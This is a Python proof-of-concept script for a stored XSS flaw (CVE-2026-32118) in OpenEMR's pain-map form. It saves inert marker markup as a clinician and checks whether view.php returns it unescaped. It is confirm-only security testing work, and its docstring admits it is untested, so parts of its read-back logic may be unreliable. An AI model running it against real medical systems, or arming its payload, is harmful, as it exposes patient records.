#!/usr/bin/env python3
"""
CVE-2026-32118 — OpenEMR Graphical Pain Map (clickmap) stored XSS. Confirm-only.

Mechanism (GHSA-55qj-x8wh-m4rm): the painmap encounter form stores marker annotation
text in form_painmap.data with SQL escaping only; C_AbstractClickmap::set_context()
emits it into a JS literal in the rendered form, so stored markup/JS is returned
unsanitized. This PoC (as a clinician) stores a BENIGN unique marker and verifies it is
persisted and reflected back in the re-opened form unescaped — proving the stored-XSS
surface without executing any active script.

LAB PREREQUISITE: the Graphical Pain Map form must be installed. Logged runs against
8.0.0.0 on :8089 show save.php failing with "SQL Escaping ERROR ... form_painmap",
which indicates the table is missing. No PoC change can fix that: install and enable the
form as an administrator (Forms Administration) first. Until then this PoC exits 3.
This revision has not been run, and the view.php read-back is based on general OpenEMR
knowledge because the container source could not be read.

Interface matches run_poc.py: --target --user --password --site --probe-file.
Short forms -t, -u, -P and -f are accepted for target, user, password and probe-file.
--target falls back to $AMENDER_TARGET, then to the local 8.0.0.0 lab on :8089.
--password has no built-in value, so it must still be supplied for login to succeed.
Exit 0 = marker stored and reflected unsanitized; 2 = not confirmed; 3 = env error.
"""
import argparse, html, json, os, re, sys, uuid
import requests
requests.packages.urllib3.disable_warnings()

MARKER = "AMNDRXSS32118"
PID = "1001"
ENC = "1001"


def login(s, base, user, pw, site):
    r = s.post(f"{base}/interface/main/main_screen.php?auth=login&site={site}",
               data={"new_login_session_management": "1", "authProvider": "Default",
                     "authUser": user, "clearPass": pw, "languageChoice": "1"},
               allow_redirects=False, timeout=30, verify=False)
    loc = r.headers.get("Location", "")
    return r.status_code in (302, 303) and "main.php" in loc and "token_main" in loc


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-t", "--target",
                    default=os.environ.get("AMENDER_TARGET") or "http://localhost:8089")
    ap.add_argument("-u", "--user", default="clinician")
    ap.add_argument("-P", "--password", default="")
    ap.add_argument("--site", default="default")
    ap.add_argument("-f", "--probe-file", default=MARKER)
    a = ap.parse_args()
    base = a.target.rstrip("/")
    marker = a.probe_file or MARKER
    s = requests.Session()
    print(f"[*] Target: {base}")

    if not login(s, base, a.user, a.password, a.site):
        print("[-] Authentication failed", file=sys.stderr)
        sys.exit(2)
    print(f"[+] Authenticated as {a.user}")

    # Set patient + encounter context in session.
    s.get(f"{base}/interface/patient_file/summary/demographics.php",
          params={"set_pid": PID, "site": a.site}, timeout=30, verify=False)
    s.get(f"{base}/interface/patient_file/encounter/forms.php",
          params={"set_encounter": ENC, "site": a.site}, timeout=30, verify=False)

    # First, initialize/open a new painmap form to get a form instance
    new_form = s.get(f"{base}/interface/forms/painmap/new.php",
                     params={"site": a.site}, timeout=30, verify=False)
    print(f"[*] new.php -> HTTP {new_form.status_code}")

    # Inert markup with a per-run token, so a record left by an earlier run cannot match.
    token = f"{marker}-{uuid.uuid4().hex[:12]}"
    payload_data = json.dumps({"markers": [
        {"x": 50, "y": 50, "title": f"<img src=x data-m={token}>"}]})

    # Save via the form's save endpoint; an empty id creates a new record.
    save = s.post(f"{base}/interface/forms/painmap/save.php",
                  params={"site": a.site},
                  data={"id": "", "data": payload_data, "pid": PID, "encounter": ENC,
                        "process": "true"},
                  timeout=30, verify=False)
    print(f"[*] save.php -> HTTP {save.status_code}, len={len(save.text)}")

    if "login_screen.php" in save.text:
        print("[-] Session not valid for the form (redirected to login)", file=sys.stderr)
        sys.exit(2)
    if "SQL Escaping ERROR" in save.text and "form_painmap" in save.text:
        print("[-] Environment error: OpenEMR does not recognise the form_painmap table, so "
              "nothing was stored and the vulnerability was NOT tested. Install the "
              "Graphical Pain Map form as an administrator (Forms Administration), "
              "then re-run.", file=sys.stderr)
        sys.exit(3)

    # Read it back: report.php only defines a function, so find the saved form's id in the
    # encounter listing and re-open it through view.php, which renders the stored data.
    listing = s.get(f"{base}/interface/patient_file/encounter/forms.php",
                    params={"set_encounter": ENC, "site": a.site}, timeout=30, verify=False)
    ids = {int(i) for i in re.findall(r"painmap[^0-9<>]{0,200}?(\d+)",
                                      html.unescape(listing.text))}
    print(f"[*] candidate painmap form ids: {sorted(ids, reverse=True)}")

    # Confirm only from the re-rendered form, never from the save response. The whole JSON
    # must come back verbatim: HTML- or JS-escaping would alter its quotes or brackets.
    token_seen = False
    for form_id in sorted(ids, reverse=True):
        view = s.get(f"{base}/interface/forms/painmap/view.php",
                     params={"id": form_id, "site": a.site}, timeout=30, verify=False)
        if payload_data in view.text:
            print(f"[+] CONFIRMED: marker '{marker}' stored and reflected UNSANITIZED "
                  f"(raw markup returned by view.php?id={form_id}) — stored-XSS surface present.")
            sys.exit(0)
        token_seen = token_seen or token in view.text

    if token_seen:
        print("[-] Marker reflected but escaped or altered (consistent with patched behavior).")
        sys.exit(2)
    print("[-] Marker not reflected (save/context not established).")
    sys.exit(2)


if __name__ == "__main__":
    main()
